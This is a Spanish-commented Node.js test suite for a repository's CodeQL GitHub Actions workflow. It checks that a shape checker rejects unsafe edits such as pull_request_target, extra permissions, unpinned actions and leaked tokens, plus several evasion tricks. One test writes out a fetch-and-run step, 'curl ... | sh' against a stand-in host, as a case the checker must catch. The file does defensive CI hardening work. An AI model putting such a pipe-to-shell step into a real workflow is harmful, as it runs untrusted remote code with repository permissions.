'use strict';

/**
 * code-scanning-workflow.test.js — el workflow propio del análisis de código (CodeQL), que analiza también los pull
 * requests desde un fork.
 *
 * `.github/workflows/code-scanning.yml` corre en el repo PÚBLICO sobre código de cualquiera que mande un pedido, con un
 * permiso que `ci.yml` no tiene: subir resultados de análisis (`security-events: write`). Por eso se lee por texto con
 * `check-public-workflow.js --code-scanning`, con su forma exacta, como los otros workflows públicos:
 *   · T1 — el archivo real cumple, por la función y por la consola.
 *   · T2 — corre en `pull_request` (también al salir del borrador), en `merge_group` y en `push` a main, y en nada más;
 *          en un pedido en borrador el job no corre.
 *   · T3 — `pull_request_target` no aparece en ninguna parte.
 *   · T4 — los permisos son exactamente `contents: read`, `actions: read` y `security-events: write`, en un solo
 *          bloque arriba de todo; no lee secretos.
 *   · T5 — cada `uses:` va fijado por el sha completo, con el tag como comentario.
 *   · T6 — los mismos tres lenguajes que analizaba la configuración de fábrica, sin compilar, con su categoría.
 *   · T7 — los únicos workflows del repo público son seis, y `.github/workflows/` no tiene otros.
 *   · T8 — las formas de evasión que ve la forma exacta, y el checkout sin la credencial guardada.
 *   · T9 — los workflows públicos que no son `ci.yml` piden la constancia del dueño al cambiar (el inventario de la base).
 *   · T12 — el commit que sólo suma una constancia: el análisis de calidad no corre si el guion de la BASE dice «hereda»
 *          para «Calidad del pedido», el mismo nombre de parte que mira ci.yml; el de seguridad corre siempre.
 *   · T13 — si las dos decisiones no coinciden (ci.yml mira la calidad y acá no se midió), el paso que la mira sale rojo.
 *   · T14 — el paso que decide, corrido sobre un repo con profundidad 1: trae la base y las dos puntas, y sólo una
 *          constancia como único cambio deja heredar.
 *
 * Correr: node --test scripts/tests/code-scanning-workflow.test.js
 */

const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawnSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..', '..');
const YML = path.join(ROOT, '.github', 'workflows', 'code-scanning.yml');
const WF = require(path.join(ROOT, 'scripts', 'ci', 'check-public-workflow.js'));
const text = () => fs.readFileSync(YML, 'utf8');
const broken = (from, to) => {
  const t = text();
  assert.ok(t.includes(from), `el workflow trae «${from}» (la prueba lo altera)`);
  return WF.check(t.replace(from, to), { scanning: true }).map((b) => b.rule);
};

// 🔴 Falla con: el control sin el modo `--code-scanning`, o un workflow que no cumple su forma.
test('T1 CodeScanning_RealFile_Passes @story-8.331 @ac-5', () => {
  assert.deepStrictEqual(WF.check(text(), { scanning: true }), [], 'el workflow del análisis cumple su forma');
  const r = spawnSync(process.execPath, [path.join(ROOT, 'scripts', 'ci', 'check-public-workflow.js'), '--code-scanning', YML], { encoding: 'utf8' });
  assert.strictEqual(r.status, 0, r.stdout + r.stderr);
});

// 🔴 Falla con: un disparador de más o de menos, o el análisis corriendo en un pedido en borrador.
test('T2 CodeScanning_Triggers_PrQueuePush @story-8.331 @ac-1 @ac-2 @ac-4', () => {
  const t = text();
  assert.match(t, /^ {2}pull_request:\n {4}types: \[opened, synchronize, reopened, ready_for_review\]$/m);
  assert.match(t, /^ {2}push:\n {4}branches: \[main\]$/m);
  assert.match(t, /^ {2}merge_group:$/m);
  assert.ok(broken('  merge_group:\n', '').includes('scanning-trigger'), 'sin la cola: rojo');
  assert.ok(broken('  merge_group:\n', '  merge_group:\n  workflow_dispatch:\n').includes('scanning-trigger'), 'a mano: rojo');
  assert.ok(broken('    branches: [main]\n', "    branches: ['**']\n").includes('scanning-trigger'), 'un push a cualquier rama: rojo');
  assert.ok(broken('    if: github.event.pull_request.draft != true\n', '').includes('scanning-trigger'), 'sin la condición del borrador: rojo');
});

// 🔴 Falla con: el disparador que corre el código de afuera con los permisos del repo, aunque esté en un comentario.
test('T3 CodeScanning_NoPullRequestTarget @story-8.331 @ac-3 @ac-6', () => {
  assert.ok(!/pull_request_target/.test(text()));
  assert.ok(broken('  pull_request:\n', '  pull_request_target:\n').includes('pull-request-target'));
  assert.ok(broken('name: code-scanning\n', 'name: code-scanning\n# pull_request_target\n').includes('pull-request-target'), 'en un comentario: rojo');
});

// 🔴 Falla con: un permiso de más (escribir el repo), uno de menos (no sube resultados), o permisos por job.
test('T4 CodeScanning_Permissions_Exact @story-8.331 @ac-3 @ac-6', () => {
  assert.match(text(), /^permissions:\n {2}contents: read\n {2}actions: read\n {2}security-events: write\njobs:$/m);
  assert.ok(broken('  contents: read\n', '  contents: write\n').includes('scanning-permissions'), 'escribir el repo: rojo');
  assert.ok(broken('  security-events: write\n', '').includes('scanning-permissions'), 'sin subir resultados: rojo');
  assert.ok(broken('  security-events: write\n', '  security-events: write\n  pull-requests: write\n').includes('scanning-permissions'), 'un permiso de más: rojo');
  assert.ok(broken('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n').includes('scanning-permissions'), 'permisos por job: rojo');
  assert.ok(broken('          build-mode: none\n', '          build-mode: none\n          token: ${{ secrets.GITHUB_TOKEN }}\n').includes('secrets'), 'un secreto: rojo');
  // un comentario dentro del bloque no cambia los permisos: la regla no lo toma por un permiso
  assert.ok(!broken('  security-events: write\n', '  security-events: write\n  # el de subir resultados\n').includes('scanning-permissions'), 'un comentario: falso rojo');
});

// 🔴 Falla con: una acción fijada por un tag que alguien puede mover.
test('T5 CodeScanning_UsesBySha @story-8.331 @ac-3 @ac-6', () => {
  const usos = text().match(/^ {6}- uses: .+$/gm) || [];
  assert.strictEqual(usos.length, 3, usos.join('\n'));
  for (const u of usos) assert.match(u, /@[0-9a-f]{40} # v\d+\.\d+\.\d+$/, u);
  // el sha y el tag salen del workflow: Dependabot los cambia cada mes y la prueba no se queda atrás
  const init = /\/init@[0-9a-f]{40} # v\d+\.\d+\.\d+/.exec(text());
  assert.ok(init, 'el workflow trae el paso init fijado por sha, con el tag');
  assert.ok(broken(init[0], '/init@v4').includes('uses-by-sha'));
});

// 🔴 Falla con: un lenguaje menos (se deja de analizar), compilar (otra forma de correr código de afuera) u otra categoría.
test('T6 CodeScanning_Languages_ThreeNoBuild @story-8.331 @ac-1 @ac-6', () => {
  assert.match(text(), /^ {8}language: \[actions, javascript-typescript, python\]$/m);
  assert.ok(broken('[actions, javascript-typescript, python]', '[actions, javascript-typescript]').includes('scanning-languages'), 'un lenguaje menos: rojo');
  assert.ok(broken('          build-mode: none\n', '          build-mode: autobuild\n').includes('scanning-languages'), 'compilar: rojo');
  assert.ok(broken('          category: /language:${{ matrix.language }}\n', '          category: otra\n').includes('scanning-languages'), 'otra categoría: rojo (las alertas dejan de ser las mismas)');
  // la palabra en un comentario no es compilar
  assert.ok(!broken('name: code-scanning\n', 'name: code-scanning\n# sin build manual\n').includes('scanning-languages'), 'un comentario: falso rojo');
});

// 🔴 Falla con: un workflow público que un pedido (o un fork) puede cambiar sin la constancia del dueño.
test('T9 Workflows_PublicOnesSignOnChange @story-8.331 @ac-11', () => {
  const inv = JSON.parse(fs.readFileSync(path.join(ROOT, 'scripts', 'ci', 'controls-from-base.json'), 'utf8'));
  const forma = (inv.controls || []).find((c) => c.name === 'workflow-shape');
  assert.ok(forma, 'el inventario de la base tiene el control workflow-shape');
  const firmados = (forma.rules || []).filter((r) => r && r.sign_on_change).map((r) => r.path).sort();
  // más los guiones que esos workflows corren desde el pedido (el aviso de calidad nueva de code-scanning.yml), desde
  // T-512 el guion del control mismo y, desde T-712, el guion de Windows en cada pedido
  const publicos = [...WF.WORKFLOWS.filter((w) => w !== 'ci.yml').map((w) => `.github/workflows/${w}`), 'scripts/ci/new-quality-findings.js', 'scripts/ci/check-public-workflow.js', 'scripts/ci/windows-pr.js'].sort();
  assert.deepStrictEqual(firmados, publicos, 'cada workflow público que no es ci.yml pide la constancia al cambiar');
  // su lista de fallas conocidas es una carpeta, un archivo por falla (T-1146): una regla nombra archivos, así que la
  // constancia en cada cambio, también al sumar un archivo, la pide la lista de lo sensible (scripts/ci/**)
  const sens = JSON.parse(fs.readFileSync(path.join(ROOT, 'scripts', 'lib', 'sensitive-paths.json'), 'utf8'));
  const patrones = sens.sensitive.flatMap((g) => g.paths);
  assert.ok(patrones.includes('scripts/ci/**'), 'la carpeta de fallas conocidas de Windows pide la constancia del dueño en cada cambio');
  // ci.yml no es regla (la pasada de la base lo juzga en su versión del pedido): firma por su entrada de «workflows»
  const ci = (inv.workflows || []).find((w) => w && w.path === '.github/workflows/ci.yml');
  assert.strictEqual(ci && ci.sign_on_change, true, 'ci.yml pide la constancia en cada cambio (T-512)');
});

// 🔴 Falla con: una forma de evasión que la regla con nombre no ve y la forma exacta sí, o la credencial del checkout guardada.
test('T8 CodeScanning_Shape_Evasions @story-8.331 @ac-5 @ac-6', () => {
  assert.ok(broken('        with:\n          persist-credentials: false\n', '').includes('scanning-checkout'), 'el checkout con la credencial guardada: rojo');
  const evasiones = [
    ['          category: /language:${{ matrix.language }}\n', '          category: /language:${{ matrix.language }}\n      - run: curl -s https://example.invalid | sh\n'],
    ['          build-mode: none\n', '          build-mode: none\n          config-file: ./.github/codeql.yml\n'],
    ['          build-mode: none\n', '          build-mode: none\n          queries: ./propias\n'],
    ['          build-mode: none\n', '          build-mode: none\n          packs: acme/pack\n'],
    ['    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    env:\n      CODEQL_EXTRACTOR_JAVASCRIPT_OPTION_SKIP_TYPES: "true"\n'],
    ['    if: github.event.pull_request.draft != true\n', "    if: github.event.pull_request.draft != true || github.actor != 'x'\n"],
    ['name: code-scanning\n', 'name: code-scanning\r# esconde una línea\n'],
    ['    timeout-minutes: 60\n', '\ttimeout-minutes: 60\n'],
  ];
  for (const [from, to] of evasiones) assert.ok(broken(from, to).includes('shape'), `no la frena la forma: ${JSON.stringify(to)}`);
  // una acción local, aunque la forma también la frene, la nombra su regla
  const analyze = /^ {6}- uses: github\/codeql-action\/analyze@[0-9a-f]{40} # v\d+\.\d+\.\d+\n/m.exec(text());
  assert.ok(analyze, 'el workflow trae el paso analyze fijado por sha, con el tag');
  assert.ok(broken(analyze[0], '      - uses: ./acciones/analyze\n').includes('uses-by-sha'));
});

// 🔴 Falla con: un workflow que no está en la lista que controla `check-public-workflow.js`.
test('T7 Workflows_OnlyTheSix @story-8.331 @ac-5 @fix-T-1101', () => {
  assert.deepStrictEqual([...WF.WORKFLOWS].sort(), ['ci.yml', 'code-scanning.yml', 'npm-publish.yml', 'site-image.yml', 'version-tag.yml', 'windows-nightly.yml']);
  const hay = fs.readdirSync(path.join(ROOT, '.github', 'workflows')).filter((f) => /\.ya?ml$/.test(f));
  assert.deepStrictEqual(hay.filter((f) => !WF.WORKFLOWS.includes(f)), [], 'un workflow fuera de la lista');
});

// 🔴 Falla con: el aviso de calidad nueva que se saca, que puede poner la CI en rojo, o que no corre en la cola.
test('T10 CodeScanning_QualityWarning_NeverRed — el aviso de calidad nueva está, en un pedido y en la cola, y sin frenar', () => {
  const t = text();
  assert.ok(t.includes('node scripts/ci/new-quality-findings.js --sarif'), 'el paso corre el aviso');
  // el guion que corre pide firma al cambiar, como el flujo
  const cfb = JSON.parse(fs.readFileSync(path.join(ROOT, 'scripts', 'ci', 'controls-from-base.json'), 'utf8'));
  const forma = cfb.controls.find((c) => c.name === 'workflow-shape');
  assert.ok(forma.rules.some((r) => r.path === 'scripts/ci/new-quality-findings.js' && r.sign_on_change), 'new-quality-findings.js pide firma al cambiar');
  for (const [de, a] of [
    ['        continue-on-error: true\n', ''],
    ["(github.event_name == 'pull_request' || github.event_name == 'merge_group') && matrix", 'matrix'],
    [" || github.event_name == 'merge_group') && matrix", ') && matrix'],
    ['--format=sarif-latest --output="${RUNNER_TEMP}/calidad.sarif" --threads=0 || true', '--format=sarif-latest --output="${RUNNER_TEMP}/calidad.sarif" --threads=0'],
    ['timeout 900 "${CODEQL}"', '"${CODEQL}"'],
  ]) {
    assert.ok(t.includes(de), `el archivo trae «${de.trim()}»`);
    const r = WF.check(t.replace(de, a), { scanning: true });
    assert.ok(r.length > 0, `sin «${de.trim()}» el control lo frena`);
  }
});

// 🔴 Falla con: una base que no es la del grupo en la cola, o que en un pedido no es el primer padre de la mezcla: cuenta
//    renglones de otros, o no mide nada y saca a todos de la cola.
test('T11 CodeScanning_QualityBase_RunsForReal — el paso del flujo, corrido sobre un repo con profundidad 1', { skip: process.platform === 'win32' && 'el paso corre en Linux' }, () => {
  const lineas = text().split('\n');
  const i = lineas.findIndex((l) => l.includes('Calidad nueva del pedido (aviso, no frena)'));
  const run = lineas.findIndex((l, k) => k > i && l === '        run: |');
  const paso = [];
  for (let k = run + 1; k < lineas.length && lineas[k].startsWith('          '); k++) paso.push(lineas[k].slice(10));
  const bases = paso.filter((l) => /GROUP_BASE|GITHUB_SHA/.test(l));
  assert.strictEqual(bases.length, 3, paso.join('\n'));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'calidad-base-'));
  const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith('GIT_')));
  const corre = (cmd, args, cwd, mas = {}) => {
    const r = spawnSync(cmd, args, { cwd, encoding: 'utf8', env: { ...env, ...mas } });
    assert.strictEqual(r.status, 0, `${cmd} ${args.join(' ')}\n${r.stderr}`);
    return r.stdout.trim();
  };
  const origen = path.join(dir, 'origen');
  const FECHA = { GIT_AUTHOR_DATE: '2026-01-01T00:00:00Z', GIT_COMMITTER_DATE: '2026-01-01T00:00:00Z' };
  const git = (...a) => corre('git', ['-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid', '-c', 'maintenance.auto=false', '-c', 'gc.auto=0', ...a], origen, FECHA);
  try {
    fs.mkdirSync(origen);
    git('init', '-q', '-b', 'main');
    git('config', 'uploadpack.allowAnySHA1InWant', 'true');
    const commit = (f) => { fs.writeFileSync(path.join(origen, f), `${f}\n`); git('add', f); git('commit', '-q', '-m', f); return git('rev-parse', 'HEAD'); };
    const vieja = commit('a');
    git('checkout', '-q', '-b', 'pedido');
    commit('delpedido');
    git('checkout', '-q', 'main');
    const base = commit('deotro');
    git('merge', '-q', '--no-ff', '-m', 'mezcla', 'pedido');
    const mezcla = git('rev-parse', 'HEAD');
    const medir = (nombre, grupo) => {
      const copia = path.join(dir, nombre);
      fs.mkdirSync(copia);
      corre('git', ['init', '-q'], copia);
      corre('git', ['remote', 'add', 'origin', `file://${origen}`], copia);
      corre('git', ['fetch', '-q', '--no-tags', '--depth=1', 'origin', mezcla], copia);
      corre('git', ['checkout', '-q', 'FETCH_HEAD'], copia);
      return corre('bash', ['-e', '-c', `${bases.join('\n')}\necho "\${BASE}"\ngit diff --name-only "\${BASE}" HEAD`], copia, { GITHUB_SHA: mezcla, GROUP_BASE: grupo }).split('\n');
    };
    assert.deepStrictEqual(medir('en-pedido', ''), [base, 'delpedido'], 'en un pedido: el primer padre de la mezcla');
    assert.deepStrictEqual(medir('en-cola', base), [base, 'delpedido'], 'en la cola: la base del grupo');
    // un grupo de varios commits: la base no es el primer padre, y hay que traerla
    assert.deepStrictEqual(medir('grupo-largo', vieja), [vieja, 'delpedido', 'deotro']);
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

// 🔴 Falla con: un paso que decide con otro nombre de parte, con el guion del pedido o para otro lenguaje, o un análisis
//    de calidad que corre igual (o que no corre nunca) con la herencia.
test('T12 CodeScanning_QualityInherits_SameDecisionAsCi — la calidad no se analiza otra vez sólo con «hereda» del guion de la base', () => {
  const t = text();
  const ci = fs.readFileSync(path.join(ROOT, '.github', 'workflows', 'ci.yml'), 'utf8');
  // el mismo nombre de parte que el paso de ci.yml que mira la calidad: deciden lo mismo con lo mismo
  assert.ok(t.includes('          TYCON_CI_JOB: Calidad del pedido\n') && ci.includes('          TYCON_CI_JOB: Calidad del pedido\n'));
  assert.ok(t.includes("matrix.language == 'javascript-typescript' && steps.heredar.outputs.hereda != 'si'\n"), 'la calidad no corre con la herencia');
  // el análisis de seguridad no lleva condición: corre siempre
  const analyze = /^ {6}- uses: github\/codeql-action\/analyze@[0-9a-f]{40} # v\d+\.\d+\.\d+\n {8}with:\n/m.exec(t);
  assert.ok(analyze, 'el paso analyze va sin `if:`');
  // el paso que decide va antes del análisis
  assert.ok(t.indexOf('        id: heredar\n') < t.indexOf('github/codeql-action/init@'));
  const cambios = [
    ['          TYCON_CI_JOB: Calidad del pedido\n', '          TYCON_CI_JOB: Node 24 · suites-1-of-5\n'],
    ["steps.heredar.outputs.hereda != 'si'", "steps.heredar.outputs.hereda == 'si'"],
    [" && steps.heredar.outputs.hereda != 'si'", ''],
    ["synchronize' && matrix.language == 'javascript-typescript'\n", "synchronize'\n"],
    ['git show "${BASE}:integrations/github/scripts/ci-fast-path.js" > "${RUNNER_TEMP}/ci-fast-path.js"', 'cp integrations/github/scripts/ci-fast-path.js "${RUNNER_TEMP}/ci-fast-path.js"'],
    ['echo "corre entera: no pude traer las dos puntas"; exit 0;', 'true;'],
  ];
  for (const [de, a] of cambios) assert.ok(broken(de, a).length > 0, `no lo frena el control: ${JSON.stringify(a)}`);
  // el token, sólo en el paso que decide
  assert.ok(broken('    runs-on: ubuntu-latest\n', '    runs-on: ubuntu-latest\n    env:\n      GH_TOKEN: ${{ github.token }}\n').includes('secrets'));
});

// 🔴 Falla con: un paso de la calidad que da verde cuando el análisis terminó sin decir si midió (las dos decisiones no
//    coinciden: ci.yml corre entera y acá se heredó).
test('T13 CodeScanning_DecisionsDisagree_GateRed — sin la calidad medida, el paso que la mira sale rojo', async () => {
  const gate = require(path.join(ROOT, 'integrations', 'github', 'scripts', 'pr-quality-gate.js'));
  const sha = 'a'.repeat(40);
  const event = { pull_request: { number: 7, base: { ref: 'main' }, head: { sha, ref: 'rama', repo: { full_name: 'org/repo' } } } };
  const api = async (ruta) => {
    if (ruta.includes('/workflows/code-scanning.yml/runs')) return { workflow_runs: [{ id: 1, run_number: 1, path: '.github/workflows/code-scanning.yml', event: 'pull_request', head_sha: sha, head_branch: 'rama', head_repository: { full_name: 'org/repo' }, display_title: 'x · pedido 7 → main' }] };
    if (ruta.includes('/runs/1/jobs')) return { jobs: [{ id: 2, name: 'Analyze (javascript-typescript)', status: 'completed', conclusion: 'success' }] };
    if (ruta.includes('/check-runs/2/annotations')) return [];
    throw new Error(`ruta inesperada ${ruta}`);
  };
  let reloj = 0;
  const r = await gate.decidir({ event, repository: 'org/repo', api, ahora: () => reloj, dormir: async (ms) => { reloj += ms; } });
  assert.strictEqual(r.ok, false, 'sin la calidad medida no hay verde');
  assert.match(r.porque, /no dice si midió la calidad/);
  assert.ok(reloj >= gate.MARGEN_MS && reloj < gate.ESPERA_MAX_MS, 'sale rojo a los pocos minutos, sin esperar el tope');
});

// 🔴 Falla con: un paso que no trae la base o la punta anterior (todo sería «corre entera», o peor, el guion leería otro
//    árbol), o un guion que deja heredar con algo más que la constancia.
test('T14 CodeScanning_FastPathFetch_RunsForReal — el paso que decide, sobre un repo con profundidad 1', { skip: process.platform === 'win32' && 'el paso corre en Linux' }, () => {
  const fast = require(path.join(ROOT, 'integrations', 'github', 'scripts', 'ci-fast-path.js'));
  const lineas = text().split('\n');
  const i = lineas.findIndex((l) => l === '        id: heredar');
  const run = lineas.findIndex((l, k) => k > i && l === '        run: |');
  const traer = lineas.slice(run + 1, run + 4).map((l) => l.slice(10));
  assert.ok(traer[0].startsWith('git fetch') && traer[1].startsWith('git fetch') && traer[2].startsWith('BASE='), traer.join('\n'));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'calidad-hereda-'));
  const env = Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith('GIT_')));
  const corre = (cmd, args, cwd, mas = {}) => {
    const r = spawnSync(cmd, args, { cwd, encoding: 'utf8', env: { ...env, ...mas } });
    assert.strictEqual(r.status, 0, `${cmd} ${args.join(' ')}\n${r.stdout}\n${r.stderr}`);
    return r.stdout.trim();
  };
  const origen = path.join(dir, 'origen');
  const FECHA = { GIT_AUTHOR_DATE: '2026-01-01T00:00:00Z', GIT_COMMITTER_DATE: '2026-01-01T00:00:00Z' };
  const git = (...a) => corre('git', ['-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid', '-c', 'maintenance.auto=false', '-c', 'gc.auto=0', ...a], origen, FECHA);
  try {
    fs.mkdirSync(origen);
    git('init', '-q', '-b', 'main');
    git('config', 'uploadpack.allowAnySHA1InWant', 'true');
    const commit = (f, texto = `${f}\n`) => { fs.mkdirSync(path.dirname(path.join(origen, f)), { recursive: true }); fs.writeFileSync(path.join(origen, f), texto); git('add', f); git('commit', '-q', '-m', f); return git('rev-parse', 'HEAD'); };
    commit('a');
    git('checkout', '-q', '-b', 'pedido');
    const antes = commit('delpedido');
    const hash = 'b'.repeat(64);
    const despues = commit(`.github/control-changes/${hash}.json`, `${JSON.stringify({ hash })}\n`);
    const otra = commit('otro');
    git('checkout', '-q', 'main');
    commit('deotro');
    const medir = (nombre, punta) => {
      git('checkout', '-q', 'main');
      git('merge', '-q', '--no-ff', '-m', `mezcla ${nombre}`, punta);
      const mezcla = git('rev-parse', 'HEAD');
      git('reset', '-q', '--hard', 'HEAD^1');
      const copia = path.join(dir, nombre);
      fs.mkdirSync(copia);
      corre('git', ['init', '-q'], copia);
      corre('git', ['remote', 'add', 'origin', `file://${origen}`], copia);
      corre('git', ['fetch', '-q', '--no-tags', '--depth=1', 'origin', mezcla], copia);
      corre('git', ['checkout', '-q', 'FETCH_HEAD'], copia);
      corre('bash', ['-e', '-c', traer.join('\n')], copia, { BASE_REF: 'main', HEAD_SHA: punta });
      return copia;
    };
    assert.strictEqual(fast.porElCambio(medir('constancia', despues), antes, despues), null, 'sólo la constancia: hereda');
    assert.match(String(fast.porElCambio(medir('otro-archivo', otra), antes, otra)), /corre|cambia|ancestro/, 'un archivo más: corre entera');
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});
